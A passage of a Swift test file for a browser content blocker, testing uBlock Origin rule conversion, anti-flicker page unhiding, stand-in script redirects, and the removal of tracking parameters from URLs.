        (#"gledaitv.*##+js(trusted-replace-argument, document.getElementById, 0, json:"body", condition, ad-detection-bait)"#,
         [#"gledaitv.*#%#//scriptlet('ubo:trusted-replace-argument', 'document.getElementById', '0', 'json:"body"', 'condition', 'ad-detection-bait')"#],
         "trusted-replace-argument: named option kept as uBO wrote it"),
        (#"www.youtube.com##+js(json-prune-fetch-response, a b, , propsToMatch, /\/player(\?|$)/)"#,
         [#"www.youtube.com#%#//scriptlet('ubo:json-prune-fetch-response', 'a b', '', 'propsToMatch', '/\\/player(\\?|$)/')"#],
         "json-prune-fetch-response: uBO's named request matcher stays a named pair"),
        ("example.com#@#+js(nowoif)", ["example.com#@%#//scriptlet('ubo:prevent-window-open')"], "scriptlet exception names the same scriptlet"),
        ("example.com##+js(json-edit, .a=1)", ["example.com#%#//scriptlet('ubo:json-edit', '.a=1')"], "a scriptlet only uBO has"),
        ("example.com##+js(nofab)", ["example.com#%#//scriptlet('ubo-nofab')"], "a uBO redirect resource used as a scriptlet: AdGuard's alias"),
        ("example.com##+js(no-such-scriptlet, a)", ["example.com#%#//scriptlet('ubo-no-such-scriptlet', 'a')"], "an unknown name is left to the alias table (no such scriptlet: nothing runs)"),
        ("/regex\\\\d/##+js(nowoif)", [], "regex site list dropped"),
        ("cbsnews.com>>##+js(nowoif)", ["6362736e6577732e636f6d.ancestor.blockerkit#%#//scriptlet('ubo:prevent-window-open')"],
         "`site>>`: the rule for frames below the site, under the site's ancestor name"),
        ("sterham.net,buffsports.io>>##+js(aopr, Adcash)",
         ["sterham.net#%#//scriptlet('ubo:abort-on-property-read', 'Adcash')",
          "6275666673706f7274732e696f.ancestor.blockerkit#%#//scriptlet('ubo:abort-on-property-read', 'Adcash')"],
         "`site>>` next to an ordinary site: one rule each"),
        ("lk21official.*>>##+js(nowoif)", ["6c6b32316f6666696369616c2e2a.ancestor.blockerkit#%#//scriptlet('ubo:prevent-window-open')"],
         "`name.*>>`: the entity form"),
        ("dlhd.*>>,~chatango.com##+js(rmnt, script, x)", ["646c68642e2a.ancestor.blockerkit,~chatango.com#%#//scriptlet('ubo:remove-node-text', 'script', 'x')"],
         "`site>>` with an excluded site: the exclusion stays (it names the frame)"),
        ("pahe.ink##^script:has-text(adserverDomain)", ["pahe.ink#%#//scriptlet('remove-node-text', 'script', 'adserverDomain')"],
         "HTML filter becomes remove-node-text"),
        ("example.com##^script:has-text(a):has-text(b)", [], "chained HTML filter dropped"),
        ("dvdgayonline.com###clickfakeplayer:remove-attr(href)",
         ["dvdgayonline.com#%#//scriptlet('remove-attr', 'href', '#clickfakeplayer')"], ":remove-attr()"),
        ("vk.sportsbull.jp##.hidden-by-ima:remove-class(hidden-by-ima)",
         ["vk.sportsbull.jp#%#//scriptlet('remove-class', 'hidden-by-ima', '.hidden-by-ima')"], ":remove-class()"),
        ("||ads.example.com/a.js$script,redirect=noopjs,domain=site.example", ["||ads.example.com/a.js$script,domain=site.example"],
         "redirect to an empty resource becomes a block"),
        ("||imasdk.googleapis.com/js/sdkloader/ima3.js$script,redirect=google-ima.js:5,domain=video.example|tv.example.*",
         ["||imasdk.googleapis.com/js/sdkloader/ima3.js$script,domain=video.example|tv.example.*",
          "video.example,tv.example.*#%#//scriptlet('google-ima3')"], "redirect to a stub: block + scriptlet on those sites"),
        ("||securepubads.g.doubleclick.net/tag/js/gpt.js$script,redirect=googletagservices_gpt.js:5", [],
         "a stub redirect for every site stays unconverted"),
        ("*$script,redirect-rule=noopjs,domain=site.example", [], "redirect-rule to an empty resource has nothing to do"),
        ("*$script,3p,denyallow=google.com|gstatic.com,domain=dailyuploads.net",
         ["*$script,3p,domain=dailyuploads.net", "@@||google.com^$script,3p,domain=dailyuploads.net",
          "@@||gstatic.com^$script,3p,domain=dailyuploads.net"], "denyallow becomes exceptions (converted apart: RuleBuilder)"),
        (".cz/ads/$~object,domain=~hcplzen.cz", [".cz/ads/$domain=~hcplzen.cz"], "~object dropped"),
        ("||example.com/object.js$script", ["||example.com/object.js$script"], "ordinary rule untouched"),
        ("||example.com^$removeparam=utm_source", ["||example.com^$removeparam=utm_source"], "unsupported option left to the converter"),
        ("example.com##.ad:has-text(Sponsored)", ["example.com##.ad:has-text(Sponsored)"], "procedural cosmetic rule untouched"),
    ]
    for (rule, expected, name) in cases {
        let adapted = BlockerData.adaptUblockRule(rule)
        check(adapted == expected, "uBO syntax: \(name)", "\(rule) → \(adapted)")
    }

}

// MARK: - Anti-flicker

@MainActor
func checkAntiFlicker(server: LoopbackServer) async {
    // Kite's stand-in table (`RedirectRules.kiteRules`): only where the lists block the URL unconditionally.
    let js = "||cdn.optimizely.com/js/$script → optimizely.js", pub = "||cdn.optimizely.com/public/$script → optimizely.js"
    let cases: [([String], [String], String)] = [
        (["||optimizely.com^"], [js, pub], "an unconditional block → both of Firefox's Optimizely URLs"),
        (["||optimizely.com^$3p"], [js.replacingOccurrences(of: "$script", with: "$script,third-party"),
                                    pub.replacingOccurrences(of: "$script", with: "$script,third-party")], "a third-party-only block → third-party only"),
        (["||optimizely.com/public/"], [pub], "a block of one path → that path only"),
        (["||optimizely.com^$domain=mindbodygreen.com"], [], "a block on some sites only → none"),
        (["||optimizely.com^$script,domain=~x.com"], [], "a block with other conditions → none"),
        (["||cdn.optimizely.com/js/geo.js", "||cdn.optimizely.com/*/x.js"], [], "blocks of part of the URLs only → none"),
        (["||optimizely.com^", "||optimizely.com^$badfilter"], [], "a badfiltered block → none"),
        (["||optimizely.com^", "||optimizely.com^$badfilter", "||optimizely.com/public/",
          "@@||cdn.optimizely.com/public/*.json/tag.js$domain=mobile.de", "||cdn.optimizely.com/public/*.json/tag.js$domain=mobile.de,important",
          "@@||cdn-pci.optimizely.com/public/*/sales_snippet.js$domain=talktalk.co.uk", "@@||cdn.optimizely.com/js/$domain=account.microsoft.com"],
         [pub.replacingOccurrences(of: "$script", with: "$script,domain=~mobile.de")],
         "the bundled lists' rules → /public/ only, without the site of the wildcard exception that can reach it"),
        (["||optimizely.com^", "@@||optimizely.com^*/x.js"], [], "a wildcard exception on the parent host for every site → none"),
        (["||optimizely.com^", "@@||optimizely.com^*/x.js$domain=~b.example"], [], "… or for every site but some → none"),
        (["||optimizely.com^", "@@||cdn.optimizely.com/js/$domain=account.microsoft.com", "@@||cdn.optimizely.com/public/*/x.js$image",
          "@@||cdn-pci.optimizely.com/public/*/sales_snippet.js$domain=talktalk.co.uk"], [js, pub],
         "plain exceptions (every list), image-only and unrelated-host wildcard exceptions → kept"),
        (["||example.com^"], [], "no block of the vendor → none"),
    ]
    for (lines, expected, name) in cases {
        let rules = BlockerData.kiteStandInRules(lines)
        check(rules == expected, "kite stand-ins: \(name)", "\(rules)")
    }

    // Vendor matching for the unhider: hosts and self-hosted file names only.
    let vendors: [(String, String?)] = [
        ("https://acme.tt.omtrdc.net/m2/acme/mbox/json", "Adobe Target"), ("https://www.cisco.com/c/dam/cdc/j/at.js", "Adobe Target"),
        ("https://edge.adobedc.net/ee/v2/interact", "Adobe Web SDK"), ("https://edge.adobedc.net/ee/v1/collect?configId=1", nil),
        ("https://dev.visualwebsiteoptimizer.com/j.php?a=1", "VWO"), ("https://dev.visualwebsiteoptimizer.com/cdn/edrv/nc.js", "VWO"),
        ("https://dev.visualwebsiteoptimizer.com/collect/events/1", nil), ("https://dev.visualwebsiteoptimizer.com/ping_tpc.php", nil),
        ("https://abc.kameleoon.eu/kameleoon.js", "Kameleoon"), ("https://www.example.com/js/kameleoon.min.js", "Kameleoon"),
        ("https://www.googleoptimize.com/optimize.js?id=OPT-1", "Google Optimize"),
        ("https://acme.sc.omtrdc.net/b/ss/x/1", nil), ("https://www.google-analytics.com/analytics.js", nil),
        ("https://notkameleoon.eu.example/x.js", nil), ("https://example.com/what.js", nil),
    ]
    for (url, vendor) in vendors {
        let found = BlockerData.antiFlickerVendor(for: URL(string: url)!)
        check(found == vendor, "anti-flicker vendor: \(url) → \(vendor ?? "none")", "\(found ?? "none")")
    }

    // Kite's stand-in in WebKit, forced into several shards (loopback, its own list and table): served in place of
    // a script the list blocks (which never reaches the server), the real script where an exception allows it.
    let port = server.port
    let fillers = (1...6).map { "||filler-\($0).invalid^" }.joined(separator: "\n")
    let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("antiflicker-lists", isDirectory: true))!
    let variants: [(name: String, rules: String, redirects: Int, granted: String)] = [
        // The stub where the list blocks (never requested), the real script where an exception allows it.
        ("plain", "||localhost:\(port)^\n@@||localhost:\(port)/vendor/allowed.js", 1, "vendor,allowed,ok|other|function"),
        // A wildcard exception (only in the wildcard list) that can reach the path, for every site: no stand-in.
        ("wildcard exception", "||localhost:\(port)^\n@@||localhost:\(port)/vendor/allowed.js\n@@||localhost:\(port)/vendor/*/ok.js", 0,
         "allowed,ok|vendor,other|throws"),
        // The same for the page's site only: a stand-in for every other site (`domain=~127.0.0.1`), none here.
        ("site exception", "||localhost:\(port)/vendor/\n@@||localhost:\(port)/vendor/allowed.js\n@@||localhost:\(port)/vendor/*/ok.js$domain=127.0.0.1", 1,
         "allowed,ok,other|vendor|throws"),
    ]
    for (variant, rules, expectedRedirects, expectedGranted) in variants {
        guard let lists = try? BlockerData.buildLists(rules + "\n" + fillers, shardLimit: 6, standIns: [("localhost:\(port)", "/vendor/", "optimizely.js")]),
              lists.count >= 2 else {
            check(false, "kite stand-in (\(variant)): the test list builds into several shards"); continue
        }
        let redirects = lists.map { String(decoding: $0, as: UTF8.self).components(separatedBy: #""extension-path":"/optimizely.js""#).count - 1 }
        let unless = lists.allSatisfy { variant != "site exception" || String(decoding: $0, as: UTF8.self).contains("\"unless-") }
        check(redirects.allSatisfy { $0 == expectedRedirects } && unless,
              "kite stand-in (\(variant)): \(expectedRedirects == 1 ? "its redirect leads every shard" : "left out")", "\(redirects) unless=\(unless)")
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        var identifiers: [String] = []
        for (index, json) in lists.enumerated() {
            let identifier = "blockerkit.g\(index + 1).antiflicker-smoke"
            guard let list = try? await store.compileContentRuleList(forIdentifier: identifier, encodedContentRuleList: String(decoding: json, as: UTF8.self)) else {
                check(false, "kite stand-in (\(variant)): shard \(index + 1) compiles"); continue
            }
            BlockerData.addList(list, to: configuration.userContentController)
            identifiers.append(identifier)
        }
        let page = """
        <!doctype html><body><script>window.loaded = []; window.failed = [];</script>
        <script src="http://localhost:\(port)/vendor/12345.js" onload="loaded.push('vendor')" onerror="failed.push('vendor')"></script>
        <script src="http://localhost:\(port)/vendor/allowed.js" onload="loaded.push('allowed')" onerror="failed.push('allowed')"></script>
        <script src="http://localhost:\(port)/vendor/a/ok.js" onload="loaded.push('ok')" onerror="failed.push('ok')"></script>
        <script src="http://localhost:\(port)/other/x.js" onload="loaded.push('other')" onerror="failed.push('other')"></script>
        <script>try { window.api = typeof optimizely.get('state').getVariationMap; } catch (e) { window.api = 'throws'; }</script>
        </body>
        """
        for granted in [true, false] {
            server.resetHits()
            let tab = Harness(configuration: configuration, attachBlocker: false)
            tab.grantsActions = false
            tab.extraActionLists = granted ? identifiers : []
            _ = await tab.loadHTML(page, baseURL: URL(string: "http://127.0.0.1:\(port)/page")!)
            await sleep(milliseconds: 300)
            let state = await tab.js("loaded.join(',') + '|' + failed.join(',') + '|' + window.api") as? String ?? "?"
            let targets = server.targets.filter { $0.hasPrefix("/vendor/") || $0.hasPrefix("/other/") }
            let notRequested = !targets.contains("/vendor/12345.js") && (variant == "site exception" || !targets.contains("/other/x.js"))
            if granted && BlockerData.activeActionsAvailable {
                check(state == expectedGranted && notRequested && targets.contains("/vendor/allowed.js")
                      && targets.contains("/vendor/a/ok.js") == (variant != "plain"),
                      "kite stand-in (\(variant)): stub only where the list blocks, blocked script never requested, exceptions keep the real one",
                      "loaded|failed|api=\(state) server=\(targets)")
            } else if !granted {
                let ungranted = variant == "site exception" ? "allowed,ok,other|vendor|throws"
                    : variant == "plain" ? "allowed|vendor,ok,other|throws" : "allowed,ok|vendor,other|throws"
                check(state == ungranted && notRequested,
                      "kite stand-in (\(variant)): without the navigation's grant the list decides as before", "\(state) server=\(targets)")
            }
        }
        for identifier in identifiers { try? await store.removeContentRuleList(forIdentifier: identifier) }
    }

    // The bundled lists, in a normal tab: pages hidden by an A/B vendor's anti-flicker snippet while Kite blocks
    // that vendor. Offline: the vendor's request is blocked (or answered with a stand-in) and never leaves.
    struct Snippet { let name: String; let hide: String; let request: String; let vendorURL: String; let check: String; let timeout: Int }
    let probe = "document.body"   // what must be visible
    let snippets: [Snippet] = [
        Snippet(name: "Adobe Target (at-body-style, 3 s)",
                hide: #"<script>!function(e,a,n,t){var i=e.getElementsByTagName('head')[0];var o=e.createElement('style');o.id='at-body-style';o.innerHTML=n;i.appendChild(o);setTimeout(function(){var s=e.getElementById('at-body-style');s&&s.parentNode.removeChild(s)},t)}(document,window,'body {opacity: 0 !important}',3000);</script>"#,
                request: #"<script src="https://acme.tt.omtrdc.net/m2/acme/mbox/js?mbox=target-global-mbox" async></script>"#,
                vendorURL: "https://acme.tt.omtrdc.net/m2/acme/mbox/js?mbox=target-global-mbox",
                check: "getComputedStyle(\(probe)).opacity === '1' && !document.getElementById('at-body-style')", timeout: 3000),
        Snippet(name: "VWO SmartCode (_vis_opt_path_hides, 2.5 s)",
                hide: #"<script>(function(){var d=document,t=d.createElement('style');t.id='_vis_opt_path_hides';t.appendChild(d.createTextNode('body{opacity:0 !important;filter:alpha(opacity=0) !important;background:none !important;}'));d.getElementsByTagName('head')[0].appendChild(t);setTimeout(function(){var s=d.getElementById('_vis_opt_path_hides');s&&s.parentNode.removeChild(s)},2500)})();</script>"#,
                request: #"<script src="https://dev.visualwebsiteoptimizer.com/cdn/edrv/nc-smoke.js" async></script>"#,
                vendorURL: "https://dev.visualwebsiteoptimizer.com/cdn/edrv/nc-smoke.js",
                check: "getComputedStyle(\(probe)).opacity === '1' && !document.getElementById('_vis_opt_path_hides')", timeout: 2500),
        Snippet(name: "Kameleoon (kameleoonLoadingStyleSheet before the first script, 1 s)",
                hide: #"<script>var kameleoonS=document.getElementsByTagName('script')[0];var kameleoonStn=document.createElement('style');kameleoonStn.id='kameleoonLoadingStyleSheet';kameleoonStn.appendChild(document.createTextNode('* { visibility: hidden !important; background-image: none !important; }'));kameleoonS.parentNode.insertBefore(kameleoonStn,kameleoonS);window.kameleoonDisplayPage=function(){if(kameleoonStn.parentNode)kameleoonStn.parentNode.removeChild(kameleoonStn)};window.kameleoonDisplayPageTimeOut=setTimeout(window.kameleoonDisplayPage,1000);</script>"#,
                request: #"<script src="https://smoke1234.kameleoon.eu/kameleoon.js" async></script>"#,
                vendorURL: "https://smoke1234.kameleoon.eu/kameleoon.js",
                check: "getComputedStyle(\(probe)).visibility === 'visible' && !document.getElementById('kameleoonLoadingStyleSheet')", timeout: 1000),
        Snippet(name: "Google Optimize (async-hide, 4 s)",
                hide: #"<style>.async-hide { opacity: 0 !important} </style><script>(function(a,s,y,n,c,h,i,d,e){s.className+=' '+y;h.start=1*new Date;h.end=i=function(){s.className=s.className.replace(RegExp(' ?'+y),'')};(a[n]=a[n]||[]).hide=h;setTimeout(function(){i();h.end=null},c);h.timeout=c;})(window,document.documentElement,'async-hide','dataLayer',4000,{'OPT-SMOKE':true});</script>"#,
                request: #"<script src="https://www.googleoptimize.com/optimize.js?id=OPT-SMOKE" async></script>"#,
                vendorURL: "https://www.googleoptimize.com/optimize.js?id=OPT-SMOKE",
                check: "getComputedStyle(document.documentElement).opacity === '1' && !document.documentElement.classList.contains('async-hide')", timeout: 4000),
    ]
    let blocker = ContentBlocker.shared
    // Records when the page became visible (ms after navigation start), from the page itself.
    func watcher(_ condition: String) -> String {
        "<script>(()=>{const t=()=>{try{if(\(condition)){window.visibleAt=performance.now();return true}}catch(e){}return false};"
            + "if(!t()){const o=new MutationObserver(()=>{if(t())o.disconnect()});o.observe(document,{childList:true,subtree:true,attributes:true});}})();</script>"
    }
    for snippet in snippets {
        let tab = Harness()
        let runs = blocker.antiFlickerRuns
        // Head: the hiding snippet, then the request it waits for; a watcher at the end of the body.
        let html = "<!doctype html><html><head><script>window.start=1</script>\(snippet.hide)\(snippet.request)</head>"
            + "<body><div class='personalization-container'>content</div>\(watcher(snippet.check))</body></html>"
        _ = await tab.loadHTML(html, baseURL: URL(string: "https://www.antiflicker-smoke.example/")!)
        await sleep(milliseconds: 250)
        let visible = await tab.js(snippet.check) as? Bool ?? false
        let at = await tab.js("window.visibleAt ?? -1") as? Double ?? -1
        let blocked = tab.actions.contains { $0.url == snippet.vendorURL && $0.kind == "blockedLoad" }
        check(visible && at >= 0 && at < 1000 && blocked && blocker.antiFlickerRuns == runs + 1,
              "anti-flicker: \(snippet.name) — visible at once, the vendor's request still blocked",
              "visible=\(visible) at=\(Int(at)) ms (snippet timeout \(snippet.timeout) ms) blocked=\(blocked) runs=\(blocker.antiFlickerRuns - runs) actions=\(tab.actions.map(\.url))")
        if visible, at >= 0 { measure("anti-flicker: \(snippet.name) visible after", at) }
    }
    // The request blocked before the snippet has run (parser blocked on a slow script, the preload scanner ahead):
    // the unhide script waits for the snippet until DOMContentLoaded.
    do {
        let tab = Harness()
        let runs = blocker.antiFlickerRuns
        let target = snippets[0]
        let html = "<!doctype html><html><head><script>window.start=1</script>\(target.request)<script src='http://127.0.0.1:\(port)/slow.js'></script>"
            + "\(target.hide)</head><body>\(watcher(target.check))</body></html>"
        _ = await tab.loadHTML(html, baseURL: URL(string: "http://www.antiflicker-smoke.example/")!)
        await sleep(milliseconds: 250)
        let visible = await tab.js(target.check) as? Bool ?? false
        let at = await tab.js("window.visibleAt ?? -1") as? Double ?? -1
        let slow = await tab.js("window.slow === true") as? Bool ?? false
        check(visible && slow && at >= 0 && at < 1500 && blocker.antiFlickerRuns == runs + 1,
              "anti-flicker: request blocked before the snippet hid the page → unhidden when the snippet runs",
              "visible=\(visible) at=\(Int(at)) ms slow=\(slow) runs=\(blocker.antiFlickerRuns - runs)")
    }
    // Controls: another blocked tracker leaves the snippet alone (it only answers its own vendor's block), and a
    // page without an A/B vendor gets no script at all.
    do {
        let tab = Harness()
        let runs = blocker.antiFlickerRuns
        _ = await tab.loadHTML("<!doctype html><html><head>\(snippets[0].hide)<script src='https://0emm.com/t.js' async></script></head><body>c</body></html>",
                               baseURL: URL(string: "https://www.antiflicker-smoke.example/")!)
        await sleep(milliseconds: 250)
        let hidden = await tab.js("getComputedStyle(document.body).opacity") as? String ?? "?"
        check(hidden == "0" && blocker.antiFlickerRuns == runs && tab.blockedURLs.contains("https://0emm.com/t.js"),
              "anti-flicker: a blocked non-vendor request leaves the page as it is (no script)", "opacity=\(hidden) runs=\(blocker.antiFlickerRuns - runs)")
        let plain = Harness()
        _ = await plain.loadHTML("<!doctype html><body><script src='https://static.hotjar.com/c/hotjar-1.js'></script><p>c</p></body>",
                                 baseURL: URL(string: "https://www.antiflicker-plain.example/")!)
        await sleep(milliseconds: 200)
        check(blocker.antiFlickerRuns == runs && !plain.blockedURLs.isEmpty, "anti-flicker: no script on a page without an A/B vendor",
              "runs=\(blocker.antiFlickerRuns - runs) blocked=\(plain.blockedURLs)")
    }
    // Firefox's Optimizely shim in place of the blocked snippet (EasyPrivacy blocks `||optimizely.com/public/`):
    // the page's unguarded `optimizely.get(...)` no longer throws; the request never leaves.
    do {
        let tab = Harness()
        _ = await tab.loadHTML("""
        <!doctype html><head><script>window.optimizely = window.optimizely || []; window.optimizely.push({type: 'page', pageName: 'smoke'});</script>
        <script src="https://cdn.optimizely.com/public/1234/s/5678_edge_helper.js" onload="window.vendor='loaded'" onerror="window.vendor='error'"></script>
        <script>try { window.variation = JSON.stringify(optimizely.get('state').getVariationMap()); } catch (e) { window.variation = 'TypeError'; }</script>
        </head><body>c</body>
        """, baseURL: URL(string: "https://www.optimizely-smoke.example/")!)
        await sleep(milliseconds: 250)
        let state = await tab.js("window.vendor + '|' + window.variation + '|' + (window.optimizely.initialized === true)") as? String ?? "?"
        let stub = tab.blockedURLs.contains { $0.hasPrefix(BlockerData.standInScheme + "://") && $0.hasSuffix("/optimizely.js") }
        if BlockerData.activeActionsAvailable {
            check(state == "loaded|{}|true" && stub, "stand-in: Optimizely's snippet answered with Firefox's shim (page script keeps running)",
                  "\(state) callbacks=\(tab.blockedURLs)")
        } else {
            check(state.hasPrefix("error|TypeError"), "stand-in: Optimizely blocked as before without redirect actions", state)
        }
        check(blocker.blockedCount(for: tab.webView) == 1, "stand-in: Optimizely counted once as blocked",
              "count=\(blocker.blockedCount(for: tab.webView)) callbacks=\(tab.blockedURLs)")
    }
}

// MARK: - Redirect actions

@MainActor
func checkRedirectActions(server: LoopbackServer) async {
    // Conversion.
    let converted = try? BlockerData.redirectRules([
        "||ads.example.com/a.js$script,redirect=noopjs,domain=site.example",
        "||imasdk.googleapis.com/js/sdkloader/ima3.js$script,redirect=google-ima.js:5,domain=video.example",
        "*$script,redirect=noopjs",                                         // every script of every site: left out
        "||ads.example.com/m.mp3$media,redirect=noopmp3-0.1s",              // no media stand-in: left out
        "||ads.example.com/r.js$script,redirect-rule=noopjs",               // only-if-blocked: no WebKit form
        "||cdn.example.com/csm*&caid=$xhr,removeparam=caid,domain=cnn.com",
        "||cdn.example.com/x$removeparam=/^ad/",                            // regex: left out
        "||cdn.example.com/y$removeparam",                                  // the whole query
        "@@||cdn.example.com/csm/keep$removeparam",
        "||cdn.example.com/z$removeparam=gone",
        "||cdn.example.com/z$removeparam=gone,badfilter",
    ])
    let redirects = converted?.redirects ?? [], parameters = converted?.parameters ?? []
    check(redirects.count == 2 && redirects.contains { $0.contains(#""extension-path":"/noop.js""#) && $0.contains("site.example") && $0.contains("script") }
          && redirects.contains { $0.contains(#""extension-path":"/google-ima.js""#) && $0.contains("video.example") },
          "redirect rules: $redirect to a stand-in → WebKit redirect (site, type kept); site-less, media and redirect-rule left out",
          "\(redirects)")
    check(parameters.count == 3 && parameters.contains { $0.contains(#""remove-parameters":["caid"]"#) && $0.contains("cnn.com") && $0.contains("fetch") }
          && parameters.contains { $0.contains(#""query":"""#) } && parameters.last?.contains("ignore-previous-rules") == true
          && !parameters.contains { $0.contains("gone") },
          "redirect rules: $removeparam → query transform, whole query, its exception last; regex and badfiltered left out", "\(parameters)")

    let available = BlockerData.activeActionsAvailable
    print("INFO: WebKit redirect actions for apps (_setActiveContentRuleListActionPatterns + _addContentRuleList:extensionBaseURL:) = \(available)")

    // A small list built as BlockerKit builds the bundled ones, forced into three shards: stand-in redirects lead
    // every shard, exceptions clear them, removals live in a list of their own, redirect-rule keeps blocking.
    let text = """
    ||127.0.0.1:\(server.port)/stand/$script
    ||127.0.0.1:\(server.port)/stand/a.js$script,redirect=noopjs
    ||127.0.0.1:\(server.port)/stand/b.js$script,redirect=noopjs
    ||127.0.0.1:\(server.port)/stand/c.js$script,redirect-rule=noopjs
    @@||127.0.0.1:\(server.port)/stand/b.js$script
    ||filler-1.invalid^
    ||filler-2.invalid^
    ||filler-3.invalid^
    ||filler-4.invalid^
    ||127.0.0.1:\(server.port)/param/$removeparam=caid
    @@||127.0.0.1:\(server.port)/param/keep$removeparam
    """
    let store = WKContentRuleListStore(url: supportDirectory.appendingPathComponent("redirect-actions", isDirectory: true))!
    guard let lists = try? BlockerData.buildLists(text, shardLimit: 8), lists.count >= 3 else {
        check(false, "redirect actions: the test list builds into several shards and a removal list"); return
    }
    for (index, json) in lists.enumerated() { print("INFO: redirect-actions test list \(index + 1): \(String(decoding: json, as: UTF8.self))") }
    let configuration = WKWebViewConfiguration()
    configuration.websiteDataStore = .nonPersistent()
    var identifiers: [String] = []
    for (index, json) in lists.enumerated() {
        let identifier = "blockerkit.g\(index + 1).redirect-smoke"
        guard let list = try? await store.compileContentRuleList(forIdentifier: identifier, encodedContentRuleList: String(decoding: json, as: UTF8.self)) else {
            check(false, "redirect actions: shard \(index + 1) compiles"); return
        }
        BlockerData.addList(list, to: configuration.userContentController)
        identifiers.append(identifier)
    }
    let page = """
    <!doctype html><body><script>window.loaded = []; window.failed = [];</script>
    <script src="http://127.0.0.1:\(server.port)/stand/a.js" onload="loaded.push('a')" onerror="failed.push('a')"></script>
    <script src="http://127.0.0.1:\(server.port)/stand/b.js" onload="loaded.push('b')" onerror="failed.push('b')"></script>
    <script src="http://127.0.0.1:\(server.port)/stand/c.js" onload="loaded.push('c')" onerror="failed.push('c')"></script>
    <script>fetch('http://127.0.0.1:\(server.port)/param/x?caid=1&k=2'); fetch('http://127.0.0.1:\(server.port)/param/keep?caid=3&k=4');</script>
    </body>
    """
    for granted in [true, false] {
        server.resetHits()
        let tab = Harness(configuration: configuration, attachBlocker: false)
        tab.grantsActions = false
        tab.extraActionLists = granted ? identifiers : []
        _ = await tab.loadHTML(page, baseURL: URL(string: "http://127.0.0.1:\(server.port)/page")!)
        await sleep(milliseconds: 400)
        let loaded = await tab.js("loaded.join(',') + '|' + failed.join(',') + '|' + (window.real || []).join(',')") as? String ?? "?"
        let targets = server.targets
        if granted && available {
            check(loaded == "a,b|c|/stand/b.js" && !targets.contains("/stand/a.js"),
                  "redirect actions: stand-in served in place of a blocked script (every shard), exception clears it, redirect-rule still blocks",
                  "loaded|failed|real=\(loaded) server=\(targets)")
            check(targets.contains("/param/x?k=2") && targets.contains("/param/keep?caid=3&k=4"),
                  "redirect actions: $removeparam removes the parameter, its exception keeps it", "\(targets)")
        } else if !granted {
            check(loaded == "b|a,c|/stand/b.js" && targets.contains("/param/x?caid=1&k=2"),
                  "redirect actions: not granted (or no SPI) → the old behaviour: blocks, parameters kept", "\(loaded) \(targets)")
        }
    }
    for identifier in identifiers { try? await store.removeContentRuleList(forIdentifier: identifier) }
    guard available else { return }

    // The bundled lists, in a normal tab: uBlock filters' stand-ins (offline: a redirected request never leaves).
    let tab = Harness()
    _ = await tab.loadHTML("""
    <!doctype html><body><script>window.state = {};</script>
    <script src="https://imasdk.googleapis.com/js/sdkloader/ima3.js" onload="state.ima='loaded'" onerror="state.ima='error'"></script>
    <script src="https://securepubads.g.doubleclick.net/tag/js/gpt.js" onload="state.gpt='loaded'" onerror="state.gpt='error'"></script>
    </body>
    """, baseURL: URL(string: "https://www.espn.com/watch")!)
    await sleep(milliseconds: 400)
    let state = await tab.js("JSON.stringify(Object.assign(state, {imaApi: typeof (window.google && google.ima && google.ima.AdsLoader), gptApi: typeof (window.googletag && googletag.pubads)}))") as? String ?? "?"
    check(state.contains(#""ima":"loaded""#) && state.contains(#""imaApi":"function""#), "stand-in: IMA SDK stub on espn.com (uBO `redirect=google-ima.js`)", state)
    check(state.contains(#""gpt":"loaded""#) && state.contains(#""gptApi":"function""#), "stand-in: gpt.js stub on any site (uBO `redirect=googletagservices_gpt.js`)", state)
    check(ContentBlocker.shared.blockedCount(for: tab.webView) == 2, "stand-in: each counted once as blocked",
          "count=\(ContentBlocker.shared.blockedCount(for: tab.webView)) actions=\(tab.actions)")
    let noGrant = Harness()
    noGrant.grantsActions = false
    _ = await noGrant.loadHTML("<!doctype html><body><script src='https://securepubads.g.doubleclick.net/tag/js/gpt.js' onerror='window.gpt=\"error\"'></script></body>",
                               baseURL: URL(string: "https://www.redirect-smoke.example/")!)
    await sleep(milliseconds: 300)
    check(await noGrant.js("window.gpt") as? String == "error", "stand-in: without the navigation's grant the request is blocked as before")

    // Tracking parameters (QueryFilter): removed on cross-site navigations, kept on same-site ones.
    let nav = Harness()
    server.resetHits()
    _ = await nav.load(URL(string: "http://localhost:\(server.port)/landing?fbclid=typed&utm_source=x&utm_medium=y&keep=1")!)
    check(nav.webView.url?.query == "keep=1" && server.targets.contains("/landing?keep=1"),
          "tracking parameters: removed from a navigation the browser starts", "\(String(describing: nav.webView.url)) \(server.targets)")
    _ = await nav.load(URL(string: "http://localhost:\(server.port)/links")!)
    _ = await nav.js("location.href = '/landing?fbclid=same&keep=2'")
    await sleep(milliseconds: 400)
    check(nav.webView.url?.query == "fbclid=same&keep=2", "tracking parameters: kept on a same-site navigation", "\(String(describing: nav.webView.url))")
    _ = await nav.js("location.href = 'http://127.0.0.1:\(server.port)/landing?gclid=cross&keep=3'")
    await sleep(milliseconds: 400)
    check(nav.webView.url?.query == "keep=3", "tracking parameters: removed on a cross-site navigation", "\(String(describing: nav.webView.url))")
    _ = await nav.load(URL(string: "http://127.0.0.1:\(server.port)/hop")!)
    await sleep(milliseconds: 300)
    check(nav.webView.url?.query == "keep=h", "tracking parameters: removed after a cross-site server redirect", "\(String(describing: nav.webView.url))")
    _ = await nav.load(URL(string: "http://localhost:\(server.port)/landing?hsCtaTracking=a&_gl=b&mkt_tok=c&ck_subscriber_id=d&keep=5")!)
    check(nav.webView.url?.query == "keep=5", "tracking parameters: names with capitals, Google's linker and the e-mail ids go", "\(String(describing: nav.webView.url))")
    _ = await nav.load(URL(string: "http://localhost:\(server.port)/unsubscribe?mkt_tok=c&ck_subscriber_id=d&keep=6")!)
    check(nav.webView.url?.query == "mkt_tok=c&ck_subscriber_id=d&keep=6", "tracking parameters: an unsubscribe page keeps the ids it needs", "\(String(describing: nav.webView.url))")
    _ = await nav.load(URL(string: "http://localhost:\(server.port)/unsubscribe?fbclid=x&mkt_tok=c")!)
    check(nav.webView.url?.query == "mkt_tok=c", "tracking parameters: and still loses the others", "\(String(describing: nav.webView.url))")
    ContentBlocker.shared.stripsTrackingParameters = false
    _ = await nav.load(URL(string: "http://localhost:\(server.port)/landing?fbclid=off")!)
    check(nav.webView.url?.query == "fbclid=off", "tracking parameters: setting off → kept", "\(String(describing: nav.webView.url))")
    ContentBlocker.shared.stripsTrackingParameters = true
}

// MARK: - Debouncing (Brave's rules, BlockerKit's Debouncer)

/// Ventura's form of the Safari 26-only rules (LegacyTriggers): what the converter writes
